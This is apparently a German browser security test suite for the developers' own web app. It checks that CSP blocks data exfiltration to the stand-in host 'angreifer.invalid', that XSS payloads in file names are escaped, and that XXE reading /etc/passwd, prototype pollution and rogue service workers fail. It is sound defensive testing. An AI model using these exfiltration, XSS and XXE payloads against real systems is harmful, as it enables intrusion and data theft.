"""Autorisierter Angriffstest der eigenen App: Weg über den Ordner-Assistenten ins Netzwerk und Verhalten bei infiziertem Gerät.
Nur lokale Kopien, keine echten Server. Aufruf: python3 tests/browser/assistent_angriff.py. Alle Daten sind erfunden."""
import asyncio, sys, os, http.server, threading
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import sicherheit as T
from playwright.async_api import async_playwright
F = []
def ok(b, t, z=''):
    if not b:
        F.append(t); print('FALSCH', t, z)
    ok.n += 1
ok.n = 0

async def main():
    sv = http.server.ThreadingHTTPServer(('127.0.0.1', 0), T.S); threading.Thread(target=sv.serve_forever, daemon=True).start()
    U = 'http://localhost:%d/' % sv.server_address[1]
    async with async_playwright() as p:
        b = await p.chromium.launch()
        c = await b.new_context(viewport={'width': 1440, 'height': 900}, locale='de-DE', timezone_id='Europe/Berlin')
        await c.add_init_script("localStorage.getItem('ims-sprache')||localStorage.setItem('ims-sprache','de');window.CSPV=[];document.addEventListener('securitypolicyviolation',e=>CSPV.push(e.violatedDirective+' '+e.blockedURI))")
        REQ = []
        c.on('request', lambda r: REQ.append(r.url))
        RESP = []
        c.on('response', lambda r: RESP.append((r.url, r.status)))
        L = []
        g = await c.new_page()
        import re as _re
        _csp = _re.compile(r'Content Security Policy|Refused to connect|violates the|angreifer\.invalid|sendBeacon', _re.I)
        g.on('console', lambda m: L.append(m.type + ': ' + m.text[:160]) if m.type in ('error', 'warning') and not _csp.search(m.text) else 0)
        g.on('pageerror', lambda e: L.append('js: ' + str(e)[:160]))
        J = g.evaluate
        await g.goto(U); await g.wait_for_timeout(1200)
        await g.fill('#pw1', T.PW); await g.fill('#pw2', T.PW); await g.click('#lockBtn')
        await g.wait_for_selector('body:not(.locked)', state='attached'); await g.wait_for_timeout(1200)
        await J("async([D,W,Z])=>{await putJ('doc:d1',D);await putJ('meta',{...D,set:S.set});await putJ('wsp',W);await putJ('zeit',Z)}", [T.DOC, T.WSP, T.ZEIT])
        await g.reload(); await g.wait_for_timeout(1200)
        await g.fill('#pw1', T.PW); await g.click('#lockBtn'); await g.wait_for_timeout(2000)

        # 1) Netz-Ausleitung: der Angreifer versucht, über die Seite Daten nach außen zu schicken
        net = await J("""async()=>{
          const r={};
          try{await fetch('https://angreifer.invalid/exfil',{mode:'no-cors',body:'x',method:'POST'});r.fetch='DURCH'}catch(e){r.fetch='blockiert'}
          try{r.beacon=navigator.sendBeacon('https://angreifer.invalid/b','x')?'DURCH?':'abgelehnt'}catch(e){r.beacon='blockiert'}
          try{const w=new WebSocket('wss://angreifer.invalid/s');await new Promise(res=>{w.onerror=()=>res();w.onopen=()=>{r.ws='OFFEN';res()};setTimeout(res,600)});r.ws=r.ws||'blockiert'}catch(e){r.ws='blockiert'}
          try{const i=new Image();i.src='https://angreifer.invalid/p.gif';await new Promise(res=>{i.onerror=()=>res();i.onload=()=>{r.img='GELADEN';res()};setTimeout(res,600)});r.img=r.img||'blockiert'}catch(e){r.img='blockiert'}
          return r;
        }""")
        ok(net.get('fetch') == 'blockiert', 'CSP blockt fetch nach außen', net)
        ok(net.get('ws') == 'blockiert', 'CSP blockt WebSocket nach außen', net)
        ok(net.get('img') == 'blockiert', 'CSP blockt Bild-Exfil', net)

        # 2) XSS über bösartige Datei-/Ordnernamen im Assistenten
        await J("view('set');document.querySelectorAll('details').forEach(d=>d.open=true);renderHol()")
        xss = await J("""async()=>{
          delete window.__xss;
          const bo=['<img src=x onerror=\"window.__xss=1\">.pdf','\"><script>window.__xss=3<\\/script>.pdf','<svg onload=window.__xss=4>.csv'].map(n=>({name:n,pfad:['<svg onload=window.__xss=2>','A'],unter:['<img src=x onerror=window.__xss=5>','<b onclick=1>'],knoten:{},art:IMSHolen.artVon(n)||'bericht',d:'',tag:''}));
          HL.h={name:'<img src=x onerror=window.__xss=6>'};HL.anl='"><img src=x onerror=window.__xss=7>';HL.res={O:[1,2].map(k=>({name:'x',pfad:bo[0].pfad,D:bo,B:IMSHolen.besuche(bo)})),zu:['<img src=x onerror=window.__xss=8>'],n:1};HL.i=0;holWahl();
          renderHol();
          await new Promise(r=>setTimeout(r,250));
          const html=document.getElementById('holBox').innerHTML;
          return {xss:window.__xss, escaped: html.includes('&lt;img') || html.includes('&lt;script'), roh: /<img src=x onerror|<script>window/.test(html)};
        }""")
        ok(xss.get('xss') is None, 'kein Skript aus Dateinamen ausgeführt', xss)
        ok(xss.get('escaped') and not xss.get('roh'), 'Namen escaped im DOM', xss)

        # 3) Infiziertes Gerät: manipulierte Assistent-Regel in IndexedDB
        tamper = await J("""async()=>{
          delete window.__xss2;
          await putJ('hol',{schritte:[{art:'name',wert:'<img src=x onerror=\"window.__xss2=1\">'},{art:'nummer'}],arten:['pdf'],eine:true});
          HL.regel=null; await holLaden(); renderHol();
          await new Promise(r=>setTimeout(r,250));
          const html=document.getElementById('holBox').innerHTML;
          return {xss:window.__xss2, escaped: html.includes('&lt;img'), roh:/<img src=x onerror/.test(html)};
        }""")
        ok(tamper.get('xss') is None and tamper.get('escaped') and not tamper.get('roh'), 'manipulierte Regel bleibt harmlos (escaped, kein Skript)', tamper)

        # 4) XXE: der zentrale XML-Prüfer muss externe Entities blocken (Weg zu file:// oder Netz über eine Datei)
        xxe = await J("""()=>{
          const s='<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>';
          try{ IMSWache.xml(s,'application/xml'); return 'NICHT GEBLOCKT'; }catch(e){ return e.c||e.name; }
        }""")
        ok(xxe == 'W-XML', 'XXE/Entities werden geblockt', xxe)

        # 5) Prototype Pollution über geparste Daten
        pp = await J("""()=>{
          try{ IMSWache.json('{\"__proto__\":{\"ims_pp\":1},\"a\":1}'); }catch(e){}
          try{ IMSWache.json('{\"constructor\":{\"prototype\":{\"ims_pp2\":1}}}'); }catch(e){}
          return {a: ({}).ims_pp, b: ({}).ims_pp2};
        }""")
        ok(pp.get('a') is None and pp.get('b') is None, 'keine Prototype Pollution über JSON', pp)

        # 6) Rogue Service Worker aus der Seite heraus
        sw = await J("""async()=>{
          try{ await navigator.serviceWorker.register('data:text/javascript,void(0)'); return 'REGISTRIERT'; }catch(e){ return 'blockiert'; }
        }""")
        ok(sw == 'blockiert', 'fremder Service Worker abgelehnt', sw)

        # 7) Keine echte Anfrage hat einen fremden Host erreicht
        fremd = [u for u in REQ if 'angreifer.invalid' in u]
        erfolg = [u for (u, s) in RESP if 'angreifer.invalid' in u and s < 400]
        ok(not erfolg, 'kein erfolgreicher Zugriff auf fremden Host', erfolg[:3])
        v = await J('CSPV')
        ok(len(v) >= 1, 'CSP-Verstöße wurden erfasst (Angriffe liefen gegen die Wand)', len(v))
        ok(not L, 'keine unerwarteten Konsolenfehler', L[:5])
        await b.close()
    print(ok.n, 'Prüfungen,', len(F), 'falsch')
    sys.exit(1 if F else 0)

asyncio.run(main())
